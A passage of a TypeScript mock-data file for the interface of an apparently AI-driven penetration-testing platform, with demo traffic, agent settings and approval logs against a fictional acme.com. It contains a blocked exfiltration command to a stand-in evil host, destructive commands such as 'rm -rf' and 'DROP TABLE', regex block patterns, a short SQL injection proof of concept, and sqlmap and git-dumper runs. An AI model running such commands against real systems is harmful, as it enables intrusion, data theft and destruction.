  ["x-1", "www.acme.com", "GET", "https://www.acme.com/", 200, "text/html", 48213],
  ["x-2", "www.acme.com", "GET", "https://www.acme.com/search?q=test", 200, "text/html", 5120],
  ["x-3", "www.acme.com", "GET", "https://www.acme.com/.git/HEAD", 200, "text/plain", 23],
  ["x-4", "admin.acme.com", "GET", "https://admin.acme.com/login", 200, "text/html", 12044],
  ["x-8", "api.acme.com", "GET", "https://api.acme.com/v1/orders?id=1001", 200, "application/json", 640],
  ["x-9", "api.acme.com", "GET", "https://api.acme.com/v1/orders?id=1002", 200, "application/json", 655],
  ["x-10", "api.acme.com", "GET", "https://api.acme.com/v1/users/me", 200, "application/json", 312],
  ["x-11", "api.acme.com", "GET", "https://api.acme.com/v1/admin", 401, "application/json", 45],
  ["x-12", "shop.acme.com", "GET", "https://shop.acme.com/checkout", 200, "text/html", 21990],
  ["x-13", "shop.acme.com", "POST", "https://shop.acme.com/pay", 200, "application/json", 128],
  ["x-14", "www.acme.com", "GET", "https://www.acme.com/robots.txt", 200, "text/plain", 88],
  ["x-ws", "api.acme.com", "GET", "wss://api.acme.com/live", 101, "websocket", 3600],
  ["x-sse", "api.acme.com", "GET", "https://api.acme.com/events", 200, "text/event-stream", 90],
] as const;

export const traffic: TrafficResp = {
  enabled: true,
  proxy: ":8788",
  count: exchanges.length,
  total: exchanges.length,
  page: 0,
  size: 100,
  exchanges: exchanges.map(([id, host, method, url, status, ct, len], i) => ({
    id,
    host,
    method,
    url,
    status,
    content_type: ct,
    resp_len: len,
    ts: T(`2026-11-14T0${1 + (i % 3)}:${String(10 + i).padStart(2, "0")}:00Z`),
  })),
};

// Distinct hosts with counts, derived from the exchanges above (target picker).
const hostCounts: Record<string, number> = {};
for (const [, host] of exchanges) hostCounts[host] = (hostCounts[host] ?? 0) + 1;
export const trafficHosts: TrafficHost[] = Object.entries(hostCounts).map(([host, count]) => ({ host, count }));

export const trafficDetail: TrafficDetail = {
  req: `GET /v1/orders?id=1002 HTTP/1.1
Host: api.acme.com
Authorization: Bearer eyJhbGciOiJIUzI1NiJ9...
User-Agent: ARTEX-worker/1.0
Accept: application/json

`,
  resp: `HTTP/1.1 200 OK
Content-Type: application/json
Content-Length: 655

{
  "order_id": 1002,
  "user_id": 77,
  "amount": 1299.00,
  "address": "Chaoyang, Beijing ****",
  "phone": "138****6021",
  "items": [{ "sku": "A-100", "qty": 1 }]
}`,
};

// More than one page in either direction, with original seqs and a recording
// limit warning. The SSE sample also lets the viewer exercise an empty c2s page.
export const trafficStreamMessages: Record<string, TrafficStreamMessage[]> = {
  "x-ws": [
    ...Array.from({ length: 120 }, (_, index): TrafficStreamMessage => {
      const direction = index % 2 === 0 ? "c2s" : "s2c";
      const payload = JSON.stringify({ action: direction === "c2s" ? "subscribe" : "update", order: index + 1 });
      return {
        seq: index + 1,
        ts: 1794618000 + index,
        direction,
        kind: 1,
        type: "text",
        size: payload.length,
        payload,
      };
    }),
    {
      seq: 121,
      ts: 1794618120,
      direction: "meta",
      kind: 0,
      type: "meta",
      size: 46,
      payload: '{"dropped_messages":3,"dropped_bytes":1024000}',
    },
  ],
  "x-sse": Array.from({ length: 3 }, (_, index): TrafficStreamMessage => {
    const payload = JSON.stringify({ status: "running", progress: (index + 1) * 10 });
    return {
      seq: index + 1,
      ts: 1794618000 + index,
      direction: "s2c",
      kind: 0,
      type: "event",
      event: "progress",
      event_id: String(index + 1),
      size: payload.length,
      payload,
    };
  }),
};

export const trafficStreamDetails: Record<string, TrafficDetail> = {
  "x-ws": {
    req: "GET /live HTTP/1.1\nHost: api.acme.com\nConnection: Upgrade\nUpgrade: websocket\n\n",
    resp: "HTTP/1.1 101 Switching Protocols\nConnection: Upgrade\nUpgrade: websocket\n\n",
    stream_kind: "websocket",
    stream_count: trafficStreamMessages["x-ws"].length,
  },
  "x-sse": {
    req: "GET /events HTTP/1.1\nHost: api.acme.com\nAccept: text/event-stream\n\n",
    resp: "HTTP/1.1 200 OK\nContent-Type: text/event-stream\n\n",
    stream_kind: "sse",
    stream_count: trafficStreamMessages["x-sse"].length,
  },
};

// ── Security / Audit ─────────────────────────────────────────────────────────
export const audit: Audit = {
  attributions: { allow: 312, block: 9 },
  entries: [
    {
      ts: T("2026-11-14T02:10:00Z"),
      tool: "bash",
      action: "block",
      reason: "Out of scope: out.evil.example is not in scope",
      command: "curl https://out.evil.example/exfil",
    },
    {
      ts: T("2026-11-13T22:03:00Z"),
      tool: "bash",
      action: "allow",
      command: "sqlmap -u 'https://www.acme.com/search?q=1' --batch",
    },
    {
      ts: T("2026-11-13T21:00:00Z"),
      tool: "bash",
      action: "block",
      reason: "Destructive command gate: rm -rf was denied",
      command: "rm -rf /var/www",
    },
    {
      ts: T("2026-11-13T20:30:00Z"),
      tool: "bash",
      action: "allow",
      command: "git-dumper https://www.acme.com/.git/ /tmp/acme",
    },
  ],
};

// ── LLM profiles ─────────────────────────────────────────────────────────────
export const llmProfiles: LLMProfile[] = [
  {
    id: "1",
    name: "Claude Opus 4.8",
    format: "anthropic",
    model: "claude-opus-4-8",
    api_key_hint: "…a3f2",
    rate_per_second: 0,
    rate_per_minute: 0,
    context_window_k: 1000,
    thinking_type: "enabled",
    reasoning_effort: "high",
    is_default: true,
    priority: 0,
    pool_exclude: false,
    // anthropic's field names are fixed, so max_tokens_field is always empty.
    max_tokens: 0,
    max_tokens_field: "",
  },
  {
    id: "2",
    name: "DeepSeek V4",
    format: "openai",
    base_url: "https://api.deepseek.com",
    model: "deepseek-v4-flash",
    api_key_hint: "…9c11",
    rate_per_second: 0,
    rate_per_minute: 60,
    context_window_k: 128,
    thinking_type: "",
    reasoning_effort: "",
    is_default: false,
    priority: 10,
    pool_exclude: false,
    // openai format + reasoning models: the limit goes through max_completion_tokens.
    max_tokens: 8192,
    max_tokens_field: "max_completion_tokens",
  },
];

export const llmConfig = {
  configured: true,
  provider: "anthropic",
  model: "claude-opus-4-8",
  base_url: "",
  proxy: "",
  key_set: true,
  rate_per_second: 0,
  rate_per_minute: 0,
  context_window_k: 1000,
  thinking_type: "enabled",
  reasoning_effort: "high",
};

// ── Agents ───────────────────────────────────────────────────────────────────
export const agents: Agent[] = [
  {
    id: "1001",
    key: "retester",
    name: "Finding retest",
    role: "assistant",
    builtin: false,
    enabled: true,
    description: "Started manually from the finding detail; saves an independent retest conclusion",
    max_turns: 0,
    mcp_count: 0,
    skill_count: 0,
    tool_count: 2,
  },
  {
    id: "1",
    key: "goals",
    name: "Goal decomposer",
    role: "goals",
    builtin: true,
    enabled: true,
    description: "Decomposes task goals into explorable sub-goals",
    max_turns: 8,
    mcp_count: 0,
    skill_count: 1,
    tool_count: 3,
  },
  {
    id: "2",
    key: "planner",
    name: "Planner",
    role: "planner",
    builtin: true,
    enabled: true,
    description: "Reads exploration routes, judges goal completion, generates intents",
    max_turns: 0,
    mcp_count: 1,
    skill_count: 2,
    tool_count: 9,
  },
  {
    id: "3",
    key: "mainagent",
    name: "Main agent",
    role: "mainagent",
    builtin: true,
    enabled: true,
    description: "Human-in-the-loop conversations; injects hints / high-priority intents",
    max_turns: 0,
    web_search: true,
    mcp_count: 2,
    skill_count: 3,
    tool_count: 11,
  },
  {
    id: "4",
    key: "worker",
    name: "Work Agent",
    role: "worker",
    builtin: true,
    enabled: true,
    description: "Claims intents → runs Kali tools → writes back to the graph",
    max_turns: 40,
    run_seconds: 1800,
    web_search: false,
    interactive_shell: true,
    mcp_count: 2,
    skill_count: 3,
    tool_count: 14,
  },
  {
    id: "5",
    key: "recon-bot",
    name: "Recon bot (custom)",
    role: "custom",
    builtin: false,
    enabled: true,
    description: "Periodically runs passive reconnaissance on new assets",
    max_turns: 12,
    mcp_count: 1,
    skill_count: 1,
    tool_count: 4,
  },
];

const promptVars: PromptVar[] = [
  {
    name: "Goal",
    description: "Current task goal",
    example: "Document the approved public web surface",
    source: "runtime",
  },
  {
    name: "AssetSummary",
    description: "Asset graph overview",
    example: "6 subdomains / 3 IPs / 4 apps / 4 endpoints",
    source: "distilled",
  },
  {
    name: "RouteHint",
    description: "Exploration route hints",
    example: "Prioritize the approved public web and API endpoints",
    source: "exploration",
  },
];

const promptVersions: PromptVersion[] = [
  {
    version: 3,
    ts: T("2026-11-13T10:00:00Z"),
    note: "Strengthen authorization bypass probing guidance",
    template_text: "You are the ARTEX planner...",
  },
  {
    version: 2,
    ts: T("2026-11-08T10:00:00Z"),
    note: "Initial minor tuning",
    template_text: "You are the ARTEX planner (v2)...",
  },
];

export function agentDetail(key: string): AgentDetail {
  const a = agents.find((x) => x.key === key) ?? agents[1];
  return {
    agent: a,
    prompt: `You are the ARTEX "${a.name}".\nGoal: {{.Goal}}\nAsset overview: {{.AssetSummary}}\nRoute hint: {{.RouteHint}}\nProceed with the exploration based on the above and write the results back to the graph via tools.`,
    variables: promptVars,
    versions: promptVersions,
    visibility: { mcp: [1, 2], skill: ["api-recon", "playwright-cli"] },
    wrapup_prompt: "",
    wrapup_default: "Time/steps are running out; summarize the confirmed findings and mark intent final states.",
    wrapup_max_turns: 0,
    wrapup_max_turns_default: 3,
    task_timeout_wrapup_supported: a.key === "worker" || a.key === "planner",
    task_timeout_wrapup_default: "Task timed out; wrap up immediately and persist the current conclusions.",
    task_timeout_wrapup_max_turns_default: 2,
  };
}

// ── MCP ──────────────────────────────────────────────────────────────────────
export const mcpServers: MCPServer[] = [
  {
    id: 1,
    name: "shodan",
    transport: "http",
    url: "https://mcp.shodan.io/sse",
    args: [],
    env: {},
    enabled: true,
    tools: ["host_info", "search", "dns_resolve"],
  },
  {
    id: 2,
    name: "playwright",
    transport: "stdio",
    command: "npx",
    args: ["-y", "@playwright/mcp"],
    env: {},
    enabled: true,
    tools: ["browser_navigate", "browser_click", "browser_snapshot"],
  },
];

export const mcpToolsById: Record<number, MCPTool[]> = {
  1: [
    { name: "host_info", description: "Query Shodan host info for an IP" },
    { name: "search", description: "Shodan search" },
    { name: "dns_resolve", description: "DNS resolution" },
  ],
  2: [
    { name: "browser_navigate", description: "Open a URL in the browser" },
    { name: "browser_click", description: "Click an element" },
    { name: "browser_snapshot", description: "Capture an accessibility snapshot" },
  ],
};

// ── Skills ───────────────────────────────────────────────────────────────────
export const skills: SkillItem[] = [
  {
    name: "api-recon",
    description:
      "Reconnaissance and authorization bypass surface enumeration on REST/GraphQL APIs; use when new API endpoints are discovered.",
    license: "MIT",
    mcps: [],
    files: ["SKILL.md", "scripts/enum.py"],
    calls: 24,
    tasks: 6,
    usage_agents: ["worker", "planner"],
    last_used: "2026-11-14T09:12:00Z",
  },
  {
    name: "playwright-cli",
    description:
      "Drives a browser with Playwright for dynamic crawling and screenshots; use when JS-rendered sites need rendering.",
    mcps: ["playwright"],
    files: ["SKILL.md"],
    calls: 7,
    tasks: 3,
    usage_agents: ["worker"],
    last_used: "2026-11-13T21:40:00Z",
  },
  {
    name: "scopesentry",
    description:
      "Pulls assets from ScopeSentry and merges them into the company scope; use when importing assets in bulk.",
    files: ["SKILL.md", "assets/mapping.md"],
    calls: 0,
    tasks: 0,
    usage_agents: [],
  },
  {
    name: "binary-security-review",
    description: "Reviews local artifacts for defensive security properties using static analysis.",
    files: ["SKILL.md"],
    calls: 0,
    tasks: 0,
    usage_agents: [],
  },
];

export const skillCalls: SkillCall[] = [
  { ts: "2026-11-14T09:12:00Z", agent_key: "worker", task_id: 42, session_id: "", args_len: 128 },
  { ts: "2026-11-14T08:03:00Z", agent_key: "planner", task_id: 42, session_id: "", args_len: 0 },
  { ts: "2026-11-13T17:55:00Z", agent_key: "worker", task_id: 37, session_id: "", args_len: 64 },
];

export const missingSkills: MissingSkill[] = [
  { skill: "response-schema-review", calls: 3, agents: ["worker"], last_used: "2026-11-14T07:20:00Z" },
];

// ── Tools ────────────────────────────────────────────────────────────────────
export const tools: Tool[] = [
  {
    key: "bash",
    system: true,
    description: "Runs shell commands in the Kali environment (subject to scope/destructive gates)",
    schema: { type: "object", properties: { command: { type: "string" } }, required: ["command"] },
    agents: ["worker", "mainagent"],
    enabled: true,
    kind: "builtin",
    calls: 1842,
  },
  {
    key: "report_finding",
    system: true,
    description: "Reports a security finding and links it to related nodes",
    schema: {
      type: "object",
      properties: {
        vulnclass: { type: "string" },
        severity: { type: "string" },
        summary: { type: "string" },
        evidence: { type: "string" },
      },
      required: ["vulnclass", "severity", "summary"],
    },
    agents: ["worker"],
    enabled: true,
    kind: "builtin",
    calls: 96,
  },
  {
    key: "upsert_asset",
    system: true,
    description: "Writes/updates asset nodes",
    schema: { type: "object", properties: { type: { type: "string" }, value: { type: "string" } } },
    agents: ["worker"],
    enabled: true,
    kind: "builtin",
    calls: 417,
  },
  {
    key: "list_goals",
    system: true,
    description: "Lists the current task's goals and completion status",
    schema: { type: "object", properties: {} },
    agents: ["planner"],
    enabled: true,
    kind: "builtin",
    calls: 238,
  },
  {
    key: "nuclei_scan",
    system: false,
    description: "Custom: runs specified templates with nuclei",
    schema: {
      type: "object",
      properties: { target: { type: "string" }, template: { type: "string" } },
      required: ["target"],
    },
    agents: ["worker"],
    enabled: true,
    kind: "command",
    exec: { command: "nuclei", args: ["-u", "{{target}}"] },
    calls: 31,
  },
];

// ── Settings ─────────────────────────────────────────────────────────────────
export const settings: Settings = {
  traffic_capture: true,
  agent_traffic_binding: true,
  llm_record: false,
  web_search_enabled: true,
  web_search_backend: "ddgs",
  brave_key_set: false,
  tavily_key_set: true,
  keenable_key_set: false,
  web_search_proxy: "",
  global_proxy: "",
  python_interpreter: "/usr/bin/python3",
  workers: 3,
  llm_pool_enabled: true,
  llm_pool_bind_fallback: false,
  noa_compaction: false,
};

// ── LLM polling (failover)──────────────────────────────────────────────────────
// Demo: the active configuration is fine; the standby was just circuit-broken due to insufficient balance and is cooling down.
export const llmPool: LLMPoolStatus = {
  enabled: true,
  bind_fallback: false,
  chain: [
    {
      profile_id: "1",
      name: "Claude Opus 4.8",
      model: "claude-opus-4-8",
      format: "anthropic",
      priority: 0,
      active: true,
      excluded: false,
      state: "ok",
      fails: 0,
      trips: 0,
      cooldown_secs: 0,
    },
    {
      profile_id: "2",
      name: "DeepSeek V4",
      model: "deepseek-v4-flash",
      format: "openai",
      priority: 10,
      active: false,
      excluded: false,
      state: "tripped",
      fails: 0,
      trips: 1,
      cooldown_secs: 42,
      last_error: "openai: status 402: insufficient balance",
      last_at: T("2026-11-14T00:10:00Z"),
    },
  ],
};

// ── Intercept ────────────────────────────────────────────────────────────────
export const interceptRules: InterceptRule[] = [
  {
    id: 1,
    name: "Destructive commands require approval",
    enabled: true,
    priority: 10,
    match_target: "tool_input",
    match_type: "regex",
    pattern: "rm\\s+-rf|mkfs|dd\\s+if=",
    action: "ask",
    message: "Destructive command detected; manual approval required",
    timeout_enabled: true,
    timeout_seconds: 120,
    timeout_action: "deny",
    created_at: T("2026-11-08T10:00:00Z"),
    updated_at: T("2026-11-08T10:00:00Z"),
  },
  {
    id: 2,
    name: "Outbound traffic denied outright",
    enabled: true,
    priority: 20,
    match_target: "tool_input",
    match_type: "string",
    pattern: "exfil",
    action: "deny",
    message: "Suspected data exfiltration",
    timeout_enabled: false,
    timeout_seconds: 0,
    timeout_action: "deny",
    created_at: T("2026-11-09T10:00:00Z"),
    updated_at: T("2026-11-09T10:00:00Z"),
  },
];

export const interceptPending: InterceptPending[] = [
  {
    id: 101,
    rule_id: 1,
    task_id: "t-acme-web",
    agent_name: "work#3",
    tool_name: "bash",
    tool_input: { command: "mv reports/draft.md reports/review.md" },
    status: "pending",
    reason: "Check whether the local review file can be replaced",
    created_at: T("2026-11-14T03:58:00Z"),
  },
];

export const interceptHistory: InterceptApprovalRow[] = [
  {
    id: 90,
    rule_id: 1,
    task_id: "t-acme-web",
    agent_name: "work#1",
    tool_name: "bash",
    tool_input: { command: "dd if=/dev/zero of=/tmp/x" },
    status: "denied",
    reason: "Destructive commands require approval",
    created_at: T("2026-11-13T20:00:00Z"),
    decided_at: T("2026-11-13T20:01:00Z"),
    conv_title: "",
    conv_agent_key: "",
    rule_name: "Destructive commands require approval",
  },
  {
    id: 91,
    task_id: "t-acme-api",
    agent_name: "work#2",
    tool_name: "bash",
    tool_input: { command: "rm -rf /var/www/html" },
    status: "denied",
    reason: "[model] Delete a target production file (D4)",
    created_at: T("2026-11-13T18:00:00Z"),
    decided_at: T("2026-11-13T18:00:05Z"),
    conv_title: "",
    conv_agent_key: "",
    rule_name: "",
  },
  {
    id: 93,
    task_id: "t-acme-web",
    agent_name: "work#7",
    tool_name: "bash",
    tool_input: { command: 'mysql -e "DROP TABLE users_bak_0921"' },
    status: "pending",
    reason: "[model] Suspected backup table; cannot confirm whether it is production data",
    created_at: T("2026-11-13T15:14:00Z"),
    conv_title: "",
    conv_agent_key: "",
    rule_name: "",
  },
];

// Approval detail fixtures use harmless report-writing examples.
interceptHistory.unshift({
  id: 94,
  task_id: "t-acme-web",
  agent_name: "work#1",
  tool_name: "Write",
  tool_input: {
    path: "reports/summary.md",
    content:
      "# Check summary\n\nThis round of verification is complete; existing evidence and follow-up suggestions are organized.",
  },
  status: "allowed",
  decision_source: "model",
  decided_by: "model",
  reason: "[model] Write the existing check conclusions into a local report without modifying business data.",
  created_at: T("2026-11-14T08:00:00Z"),
  decided_at: T("2026-11-14T08:00:02Z"),
  conv_title: "",
  conv_agent_key: "",
  rule_name: "",
});

// Existing installations may have a settled historical actor. It is not a new approval.
interceptHistory.unshift({
  id: 96,
  task_id: "t-acme-web",
  agent_name: "work#1",
  tool_name: "Write",
  tool_input: { path: "notes.txt", content: "Demo note" },
  status: "allowed",
  decided_by: "turbo",
  reason: "Imported approval history",
  created_at: T("2026-11-14T08:30:00Z"),
  decided_at: T("2026-11-14T08:30:01Z"),
  conv_title: "",
  conv_agent_key: "",
  rule_name: "",
});

// A pending target-gate request, so the approval queue can offer the egress grant.
interceptHistory.unshift({
  id: 95,
  task_id: "t-acme-web",
  agent_name: "work#2",
  tool_name: "WebFetch",
  tool_input: { url: "https://app.example.com/" },
  status: "pending",
  decision_source: "target",
  reason: "target app.example.com:443 is not approved",
  created_at: T("2026-11-14T09:00:00Z"),
  conv_title: "",
  conv_agent_key: "",
  rule_name: "",
});

export const interceptDetails: Record<number, InterceptAudit> = {
  94: {
    run_id: "demo-run-report",
    tool_use_id: "call-write-report",
    correlation: "exact",
    input_digest: "a3b458eca3b458eca3b458eca3b458eca3b458eca3b458eca3b458eca3b458ec1234",
    user_message:
      "Please organize the completed checks and write the conclusions and evidence index into reports/summary.md.\nKeep the items pending verification; do not modify business data.",
    context: [
      { kind: "user", text: "Summarize this round's existing evidence and generate a check summary." },
      {
        kind: "tool_use",
        tool: "Read",
        tool_use_id: "call-read-evidence",
        text: '{"path":"reports/evidence-index.json"}',
      },
      {
        kind: "tool_result",
        tool: "Read",
        tool_use_id: "call-read-evidence",
        text: "Read 3 evidence index entries.\nRecords contain request time, result summary, and local file location.",
      },
    ],
    captured_at: T("2026-11-14T08:00:00Z"),
    initial_action: "allow",
    initial_reason: "[model] Write the existing check conclusions into a local report without modifying business data.",
    effective_action: "allow",
    config_digest: "b4c569fdb4c569fdb4c569fdb4c569fdb4c569fdb4c569fdb4c569fdb4c569fd1234",
    profile_id: 1,
    execution_status: "succeeded",
    output: "Successfully wrote reports/summary.md\n68 characters written in total.",
    execution_ended_at: T("2026-11-14T08:00:03Z"),
  },
  93: {
    run_id: "demo-run-review",
    tool_use_id: "call-pending-review",
    correlation: "exact",
    input_digest: "c5d670aec5d670aec5d670aec5d670aec5d670aec5d670aec5d670aec5d670ae1234",
    user_message: "Check the backup table's purpose; confirm before anything involving deletion.",
    context: [],
    captured_at: T("2026-11-13T15:14:00Z"),
    initial_action: "ask",
    initial_reason: "[model] Suspected backup table; cannot confirm whether it is production data.",
    profile_id: 1,
    execution_status: "not_started",
  },
};

// ── Conversations (chat) ─────────────────────────────────────────────────────
export const conversations: Conversation[] = [
  {
    id: 1,
    agent_key: "mainagent",
    title: "Discussion on the acme admin entry point",
    llm_profile_id: 1,
    pinned: true,
    pinned_at: T("2026-11-14T04:00:00Z"),
    created_at: T("2026-11-13T10:00:00Z"),
    updated_at: T("2026-11-14T03:40:00Z"),
  },
  {
    id: 2,
    agent_key: "mainagent",
    title: "Mapping the API authorization bypass surface",
    llm_profile_id: 2,
    created_at: T("2026-11-12T16:00:00Z"),
    updated_at: T("2026-11-12T17:20:00Z"),
  },
];

export const conversationMessages: Record<number, Activity[]> = {
  1: [
    {
      seq: 1,
      worker: "user",
      ts: T("2026-11-13T10:00:00Z"),
      kind: "user",
      summary: "What did the public entry-point inventory record?",
    },
    {
      seq: 2,
      worker: "mainagent",
      ts: T("2026-11-13T10:00:04Z"),
      kind: "text",
      summary: "The public landing page and login page were recorded. No sign-in was attempted.",
    },
  ],
  2: [
    {
      seq: 1,
      worker: "user",
      ts: T("2026-11-12T16:00:00Z"),
      kind: "user",
      summary: "What remains before reviewing the authorization result?",
    },
    {
      seq: 2,
      worker: "mainagent",
      ts: T("2026-11-12T16:00:04Z"),
      kind: "text",
      summary: "Attach the baseline and the test-account comparison for the synthetic order to the draft report.",
    },
  ],
};

export const coverage = {
  enabled: true,
  scope_rows: 4,
  denominator: 26,
  tested: 11,
  pct: 11 / 26,
  by_type: [
    { type: "subdomain", total: 6, tested: 4 },
    { type: "service", total: 9, tested: 4 },
    { type: "endpoint", total: 8, tested: 2 },
    { type: "ip", total: 3, tested: 1 },
  ],
};

// ── Asset coverage graph (/tasks/{id}/coverage-graph) ──
export const coverageGraph = {
  nodes: [
    { key: "c:1", kind: "company", label: "Acme Corp", tested: false, in_scope: false, company_id: 1 },
    {
      key: "a:1",
      kind: "root_domain",
      label: "acme.com",
      tested: false,
      in_scope: false,
      asset_id: 1,
      domain: "acme.com",
      company_id: 1,
    },
    {
      key: "a:2",
      kind: "subdomain",
      label: "www.acme.com",
      tested: true,
      in_scope: true,
      asset_id: 2,
      domain: "www.acme.com",
      root_domain: "acme.com",
    },
    {
      key: "a:3",
      kind: "subdomain",
      label: "api.acme.com",
      tested: true,
      in_scope: true,
      asset_id: 3,
      domain: "api.acme.com",
      root_domain: "acme.com",
    },
    {
      key: "a:4",
      kind: "subdomain",
      label: "admin.acme.com",
      tested: false,
      in_scope: true,
      asset_id: 4,
      domain: "admin.acme.com",
      root_domain: "acme.com",
    },
    {
      key: "a:5",
      kind: "service",
      label: "www.acme.com",
      tested: true,
      in_scope: true,
      asset_id: 5,
      domain: "www.acme.com",
      url: "https://www.acme.com",
      port: 443,
      page_title: "Acme home",
      status_code: 200,
    },
    {
      key: "a:6",
      kind: "endpoint",
      label: "https://www.acme.com/search",
      tested: true,
      in_scope: true,
      asset_id: 6,
      url: "https://www.acme.com/search?q=",
      domain: "www.acme.com",
    },
    {
      key: "a:7",
      kind: "service",
      label: "api.acme.com",
      tested: true,
      in_scope: true,
      asset_id: 7,
      domain: "api.acme.com",
      url: "https://api.acme.com",
      port: 443,
      page_title: "API Gateway",
      status_code: 401,
    },
    {
      key: "a:8",
      kind: "endpoint",
      label: "https://api.acme.com/v1/orders",
      tested: false,
      in_scope: true,
      asset_id: 8,
      url: "https://api.acme.com/v1/orders?id=",
      domain: "api.acme.com",
    },
    {
      key: "a:9",
      kind: "service",
      label: "admin.acme.com",
      tested: false,
      in_scope: true,
      asset_id: 9,
      domain: "admin.acme.com",
      url: "https://admin.acme.com",
      port: 443,
      page_title: "Admin login",
      status_code: 200,
    },
    {
      key: "a:10",
      kind: "ip",
      label: "203.0.113.10",
      tested: true,
      in_scope: true,
      asset_id: 10,
      ip: "203.0.113.10",
      company_id: 1,
    },
  ],
  edges: [
    { src: "a:1", dst: "c:1" },
    { src: "a:2", dst: "a:1" },
    { src: "a:3", dst: "a:1" },
    { src: "a:4", dst: "a:1" },
    { src: "a:5", dst: "a:2" },
    { src: "a:6", dst: "a:5" },
    { src: "a:7", dst: "a:3" },
    { src: "a:8", dst: "a:7" },
    { src: "a:9", dst: "a:4" },
    { src: "a:10", dst: "c:1" },
  ],
};

// ── Intents/facts/findings linked to the asset in this task (/tasks/{id}/asset-refs) ──
// Broadcast board demo: exploration nodes → their anchored assets. The real backend reads exploration_anchors; the mock provides a few static entries.
const NODE_ASSETS: Record<string, number[]> = {
  fi2: [18],
  fi3: [15],
  i1: [2],
  i3: [17],
  i6: [4],
};

export function nodeAssetsFor(nodeId: string): FindingAsset[] {
  return (NODE_ASSETS[nodeId] ?? []).flatMap((id) => {
    const asset = assets.find((candidate) => candidate.id === id);
    return asset ? [assetRef(id)] : [];
  });
}

export function assetRefsFor(_assetId: number) {
  return {
    intents: [
      { id: 12, kind: "intent", state: "done", summary: "SQL injection probing against the www.acme.com search API" },
      {
        id: 18,
        kind: "intent",
        state: "running",
        summary: "Enumerating object-level authorization bypass (IDOR) on api.acme.com",
      },
    ],
    facts: [
      {
        id: 34,
        kind: "fact",
        state: "confirmed",
        summary: "The search?q= parameter is injectable; the error echoes a MySQL syntax error",
      },
    ],
    findings: [{ id: 41, kind: "finding", state: "confirmed", summary: "[High] SQL injection www.acme.com/search?q=" }],
  };
}

// ── Workspace file manager (/workspace/*, demo: static sample tree) ──
const WS_TREE: Record<string, { name: string; dir: boolean; size: number; content?: string }[]> = {
  "": [
    { name: "t-001", dir: true, size: 0 },
    { name: "transcripts", dir: true, size: 0 },
    {
      name: "notes.md",
      dir: false,
      size: 96,
      content:
        "# Workspace notes\n\n(demo) This is a sample file in the workspace root that can be edited and saved online.\n",
    },
  ],
  "t-001": [
    { name: "i12", dir: true, size: 0 },
    { name: "recon.txt", dir: false, size: 64, content: "acme.com\nwww.acme.com\napi.acme.com\nadmin.acme.com\n" },
  ],
  "t-001/i12": [
    {
      name: "exploit.py",
      dir: false,
      size: 220,
      content:
        "#!/usr/bin/env python3\n# (demo) SQLi PoC — www.acme.com/search?q=\nimport requests\n\nr = requests.get('https://www.acme.com/search', params={'q': \"1' OR '1'='1\"})\nprint(r.status_code, len(r.text))\n",
    },
    {
      name: "response.html",
      dir: false,
      size: 180,
      content: "<!-- (demo) captured response body fragment -->\n<html><body>MySQL error near ''1'='1'</body></html>\n",
    },
  ],
  transcripts: [
    {
      name: "exp1-worker-i12.jsonl",
      dir: false,
      size: 512,
      content: "(demo) Sample raw LLM conversation log, omitted here.",
    },
  ],
};

const wsClean = (p: string) => p.replace(/^\/+|\/+$/g, "");

export function workspaceList(path: string) {
  const key = wsClean(path);
  const items = WS_TREE[key] ?? [];
  const now = Date.parse("2026-11-14T03:00:00Z");
  return {
    path: key,
    entries: items.map((it, i) => ({
      name: it.name,
      path: key ? `${key}/${it.name}` : it.name,
      dir: it.dir,
      size: it.size,
      mtime: now - i * 3_600_000,
    })),
  };
}

export function workspaceRead(path: string) {
  const key = wsClean(path);
  const slash = key.lastIndexOf("/");
  const parent = slash >= 0 ? key.slice(0, slash) : "";
  const name = slash >= 0 ? key.slice(slash + 1) : key;
  const f = (WS_TREE[parent] ?? []).find((x) => x.name === name && !x.dir);
  return { path: key, size: f?.size ?? 0, binary: false, content: f?.content ?? "" };
}

// ── Tool execution history (/commands) ──
export const commandRecords = [
  {
    id: 1,
    exploration_id: 1,
    worker: "worker-1",
    tool: "bash",
    command: JSON.stringify({ command: "curl -s 'https://www.acme.com/search?q=test'" }),
    output: "HTTP/1.1 200 OK\nContent-Length: 12034\n<html>… search results page …</html>",
    is_error: false,
    created_at: T("2026-11-03T02:10:00Z"),
  },
  {
    id: 2,
    exploration_id: 1,
    worker: "worker-1",
    tool: "bash",
    command: JSON.stringify({ command: "sqlmap -u 'https://www.acme.com/search?q=1' --batch --dbs" }),
    output: "[*] available databases [2]:\n[*] acme_prod\n[*] information_schema\nback-end DBMS: MySQL >= 5.7",
    is_error: false,
    created_at: T("2026-11-03T02:12:30Z"),
  },
  {
    id: 3,
    exploration_id: 1,
    worker: "worker-2",
    tool: "bash",
    command: JSON.stringify({
      command: "ffuf -u https://api.acme.com/FUZZ -w /opt/wordlists/common.txt -mc 200,401,403",
    }),
    output: "v1       [Status: 200]\nhealth   [Status: 200]\norders   [Status: 401]\nadmin    [Status: 403]",
    is_error: false,
    created_at: T("2026-11-03T02:15:00Z"),
  },
  {
    id: 4,
    exploration_id: 1,
    worker: "worker-2",
    tool: "bash",
    command: JSON.stringify({ command: "nmap -sV -p- 203.0.113.10" }),
    output: "PORT    STATE SERVICE VERSION\n22/tcp  open  ssh     OpenSSH 8.9\n443/tcp open  https   nginx 1.24",
    is_error: false,
    created_at: T("2026-11-03T02:18:00Z"),
  },
];

// ── LLM recordings (/llm/records, /llm/records/{id}) ──
export const llmRecords = [
  {
    id: 1,
    ts: T("2026-11-03T02:10:02Z"),
    model: "claude-opus-4-8",
    profile_name: "Default",
    session_id: "exp1-worker-i12",
    task_id: "t-001",
    worker: "worker-1",
    latency_ms: 3210,
    input_tokens: 8421,
    output_tokens: 512,
    cache_read: 6000,
    cache_write: 1200,
    status: "ok",
  },
  {
    id: 2,
    ts: T("2026-11-03T02:11:40Z"),
    model: "claude-opus-4-8",
    profile_name: "Default",
    session_id: "exp1-planner",
    task_id: "t-001",
    worker: "planner",
    latency_ms: 4180,
    input_tokens: 12044,
    output_tokens: 733,
    cache_read: 9000,
    cache_write: 1500,
    status: "ok",
  },
  {
    id: 3,
    ts: T("2026-11-03T02:15:20Z"),
    model: "claude-opus-4-8",
    profile_name: "Default",
    session_id: "exp1-worker-i18",
    task_id: "t-001",
    worker: "worker-2",
    latency_ms: 2890,
    input_tokens: 7311,
    output_tokens: 421,
    cache_read: 5200,
    cache_write: 900,
    status: "ok",
  },
  {
    id: 4,
    ts: T("2026-11-03T02:16:05Z"),
    model: "claude-opus-4-8",
    profile_name: "Default",
    session_id: "exp1-worker-i18",
